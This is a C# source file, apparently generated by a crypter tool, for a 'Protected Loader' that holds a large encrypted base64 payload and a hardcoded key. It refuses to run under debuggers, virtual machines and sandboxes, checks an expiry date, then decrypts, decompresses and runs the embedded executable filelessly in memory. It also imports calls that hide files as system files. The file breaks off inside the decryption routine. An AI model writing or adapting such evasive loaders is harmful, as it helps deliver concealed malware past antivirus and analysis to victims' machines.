// Auto-generated Protected Loader
// Generated: 2026-05-22T23:07:49.791635
// Protection Level: HIGH

using System;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Diagnostics;
using System.Linq;
using System.Runtime.InteropServices;
using System.Threading;
using Microsoft.Win32;

namespace ProtectedLoader
{
    class Program
    {
        // Configuration de protection
        private static readonly string _encryptedPayload = @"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";
        private static readonly string _password = "RxXA7H9E8DM3^$QzU3&6nvw03Cfo^Soc";
        private static readonly string _saltB64 = "PQRI9YbpnsjFo1ERm+yiLoSCicJAXKPY9hFjRfrv/Fk=";
        private static readonly bool _antiDebug = true;
        private static readonly bool _antiVM = true;
        private static readonly bool _antiSandbox = true;
        private static readonly bool _fileless = true;
        private static readonly bool _integrityCheck = true;
        private static readonly string _expirationDate = "2026-12-31";
        [DllImport("kernel32.dll")]
        private static extern bool IsDebuggerPresent();

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CheckRemoteDebuggerPresent(IntPtr hProcess, ref bool isDebuggerPresent);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll")]
        private static extern uint SetFileAttributes(string lpFileName, uint dwFileAttributes);

        private const uint FILE_ATTRIBUTE_HIDDEN = 0x2;
        private const uint FILE_ATTRIBUTE_SYSTEM = 0x4;

        static void Main(string[] args)
        {
            try
            {
                // Verifications de securite
                if (_antiDebug && CheckDebugger())
                {
                    Environment.Exit(1);
                    return;
                }

                if (_antiVM && CheckVM())
                {
                    Environment.Exit(1);
                    return;
                }

                if (_antiSandbox && CheckSandbox())
                {
                    Environment.Exit(1);
                    return;
                }

                // Verification d'expiration
                if (_expirationDate != null)
                {
                    DateTime expiry = DateTime.ParseExact(_expirationDate, "yyyy-MM-dd", null);
                    if (DateTime.Now > expiry)
                    {
                        Environment.Exit(1);
                        return;
                    }
                }

                // Decoder le payload
                byte[] encryptedData = Convert.FromBase64String(_encryptedPayload);

                // Verification d'integrite
                if (_integrityCheck)
                {
                    byte[] storedHash = new byte[32];
                    Array.Copy(encryptedData, encryptedData.Length - 32, storedHash, 0, 32);
                    byte[] payloadData = new byte[encryptedData.Length - 32];
                    Array.Copy(encryptedData, 0, payloadData, 0, payloadData.Length);

                    using (SHA256 sha256 = SHA256.Create())
                    {
                        byte[] computedHash = sha256.ComputeHash(payloadData);
                        if (!computedHash.SequenceEqual(storedHash))
                        {
                            Environment.Exit(1);
                            return;
                        }
                    }
                    encryptedData = payloadData;
                }

                // Dechiffrement
                byte[] decryptedData = DecryptPayload(encryptedData);

                // Decompression
                byte[] exeData = DecompressPayload(decryptedData);

                // Execution
                if (_fileless)
                {
                    ExecuteFileless(exeData);
                }
                else
                {
                    ExecuteStandard(exeData);
                }
            }
            catch
            {
                Environment.Exit(1);
            }
        }

        private static bool CheckDebugger()
        {
            if (IsDebuggerPresent()) return true;
            bool debuggerPresent = false;
            CheckRemoteDebuggerPresent(GetCurrentProcess(), ref debuggerPresent);
            return debuggerPresent;
        }

        private static bool CheckVM()
        {
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher("SELECT * FROM Win32_BIOS"))
                {
                    foreach (ManagementObject obj in searcher.Get())
                    {
                        string biosInfo = obj.ToString().ToLower();
                        if (biosInfo.Contains("vmware") || biosInfo.Contains("virtualbox") ||
                            biosInfo.Contains("qemu") || biosInfo.Contains("xen"))
                            return true;
                    }
                }
            }
            catch { }
            return false;
        }

        private static bool CheckSandbox()
        {
            if (Environment.ProcessorCount < 2) return true;
            if (new Microsoft.VisualBasic.Devices.ComputerInfo().TotalPhysicalMemory < 2147483648) return true;
            return false;
        }

        private static byte[] DecryptPayload(byte[] encryptedData)
        {
            // Extraire le sel
            byte[] salt = Convert.FromBase64String(_saltB64);
